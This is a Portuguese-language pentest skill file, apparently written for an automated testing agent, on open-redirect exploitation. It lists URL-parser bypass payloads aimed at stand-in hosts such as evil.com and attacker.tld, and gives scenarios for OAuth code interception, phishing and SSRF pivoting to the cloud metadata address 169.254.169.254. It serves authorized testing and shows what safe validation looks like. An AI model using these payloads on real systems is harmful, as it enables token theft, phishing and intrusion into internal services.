---
name: open-redirect
description: Destino de redirect não confiável - phishing, roubo de code/token em OAuth/OIDC, bypass de allowlist e pivô para SSRF via divergências de parser de URL
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# Open Redirect

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Quando a aplicação decide para onde enviar o navegador (ou o fetcher do servidor) a
partir de um valor que o usuário influencia. Um destino mal validado habilita phishing em
domínio confiável, interceptação de code/token em OAuth/OIDC/SAML e, em fetchers que
seguem 3xx, pivô para SSRF. A raiz é quase sempre uma divergência entre como o validador
interpreta a URL e como o navegador a navega. Trate todo destino como não confiável:
canonize e imponha allowlist exata por scheme, host e path.

## Pré-requisitos / escopo
- Engajamento autorizado e com escopo válido (``anubis.guard.scope``); alvo in-scope
  antes de qualquer teste.
- Sandbox de pé e proxy de evidência capturando os pares request/response.
- Perfil de ruído/budget definido. Aponte PoCs para infraestrutura própria/controlada e
  evite enviar vítimas reais a destinos externos.

## Procedimento
Mapeie primeiro os pontos de injeção. Os parâmetros clássicos são `redirect`, `url`,
`next`, `return_to`, `returnUrl`, `continue`, `goto`, `target`, `callback`, `out`, `dest`,
`back`, `to`, `r`, `u`; nos fluxos de identidade, `redirect_uri`,
`post_logout_redirect_uri`, `RelayState` e `state`; no cliente, `router.push`/`replace`,
`location.assign`/`href`, meta refresh e `window.open`; e nos headers, `Host`,
`X-Forwarded-Host`/`Proto` e eco de `Location` no servidor. As superfícies de maior valor
são login/logout, reset de senha, SSO/OAuth, gateways de pagamento, links de
e-mail/convite/verificação e redirectors `/out` ou `/r`.

O trabalho central é atacar a divergência de parser. Explore userinfo
(`https://trusted.com@evil.com`, e variantes `trusted.com%40evil.com`), barras invertidas
e protocol-relative (`trusted.com\evil.com`, `///evil.com`, `/\evil.com`), whitespace e
controle (`http%09://evil.com`, `http%0A://evil.com`), fragmento e query
(`trusted.com#@evil.com`, `trusted.com?//@evil.com`, `?next=//evil.com#@trusted.com`) e
Unicode/IDNA (punycode, ponto fullwidth `trusted.com。evil.com`, ponto final). Nas
codificações, dupla codificação (`%2f%2fevil.com`, `%252f%252fevil.com`), caixa mista e
smuggling de scheme (`hTtPs://evil.com`, `http:evil.com`), e variantes numéricas de IP
(decimal `2130706433`, octal `0177.0.0.1`, hex `0x7f.1`, IPv6 `[::ffff:127.0.0.1]`).

### Onde a validação falha

A evasão de allowlist costuma vir de checagem por substring/regex (permite
`trusted.com.evil.com`), wildcard frouxo (`*.trusted.com` casa
`attacker.trusted.com.evil.net`), falta de pinning de scheme (`data:`, `javascript:`,
`file:` aceitos) e deriva de caixa/IDN entre validador e navegador. A validação robusta,
que você usa como baseline do que é seguro, canoniza com um único parser moderno (WHATWG
URL), compara scheme exato e hostname pós-IDNA contra allowlist explícita (com prefixo de
path exato opcional), exige HTTPS absoluto e rejeita `//` e schemes desconhecidos.

Em OAuth/OIDC/SAML, usar um open redirect em domínio confiável como `redirect_uri`
permite interceptar o code; checagens fracas de prefixo/sufixo (`https://trusted.com` ->
`https://trusted.com.evil.com`) e canonização de path (`/oauth/../../@evil.com`) abrem a
porta, e `post_logout_redirect_uri` costuma ser validado com menos rigor. Nos vetores
client-side, `location.href`/`assign`/`replace` com entrada do usuário, meta refresh
`content=0;url=USER_INPUT` e roteadores de SPA (`router.push(searchParams.get('next'))`).
Proxies reversos podem alterar a URL absoluta via `Host`/`X-Forwarded-*`, e cadeias de
múltiplos saltos frequentemente só validam o primeiro. Para encadear com SSRF, mire
fetchers do servidor (previewers, unfurlers) que seguem 3xx e combine com um redirect em
domínio da allowlist para alcançar alvos internos (`169.254.169.254`, localhost).

### Cenários

Interceptação de code OAuth: defina `redirect_uri` como
`https://trusted.example/out?url=https://attacker.tld/cb`; o IdP entrega o code a
trusted.example, que redireciona para attacker.tld; troque o code por tokens e demonstre
o acesso. Phishing: envie `/login?next=https://attacker.tld/fake` no domínio confiável; a
vítima autentica e o navegador vai para a página clonada. Evasão interna: o unfurler busca
`https://trusted.example/out?u=http://169.254.169.254/latest/meta-data` e segue o redirect
para o metadata.

### Fluxo e validação

Ordem prática: inventarie as superfícies; monte a matriz scheme x host x path com as
formas de codificação/unicode; compare a canonização do servidor com a navegação real do
navegador (as diferenças revelam os bypasses); teste múltiplos saltos; e prove o impacto
(phishing, interceptação de code OAuth, egresso interno).

Para validar, produza uma URL mínima que navegue para um domínio externo pela superfície
vulnerável, com captura da barra de endereço completa; mostre o bypass da validação
declarada usando variantes de canonização; prove que, em múltiplos saltos, só o primeiro é
validado; e, para OAuth/SAML, demonstre a entrega do code/RelayState a um endpoint
controlado. Descarte como falso positivo o redirect restrito a caminho relativo de mesma
origem com normalização robusta, o `redirect_uri` pré-registrado exato com verificador
estrito, o validador que usa um parser canônico comparando host pós-IDNA e scheme, e o
prompt que mostra o destino final exato antes de navegar.

## Evidência a capturar
- Par request/response HTTP verbatim do proxy e a URL mínima do payload,
- a captura da barra de endereço (ou do code/RelayState entregue ao endpoint do atacante)
  provando a navegação para fora do domínio confiável,
- PoC mínimo com os passos de reprodução, incluindo a cadeia de múltiplos saltos quando
  aplicável.

## Saída esperada
Findings verificados (``verified``/``reproducible``) com severidade, CVSS, classe OWASP e
evidência vinculada. O destino só é seguro quando restringido após a canonização, então
reporte toda divergência entre validador e navegador que leve a um host externo.
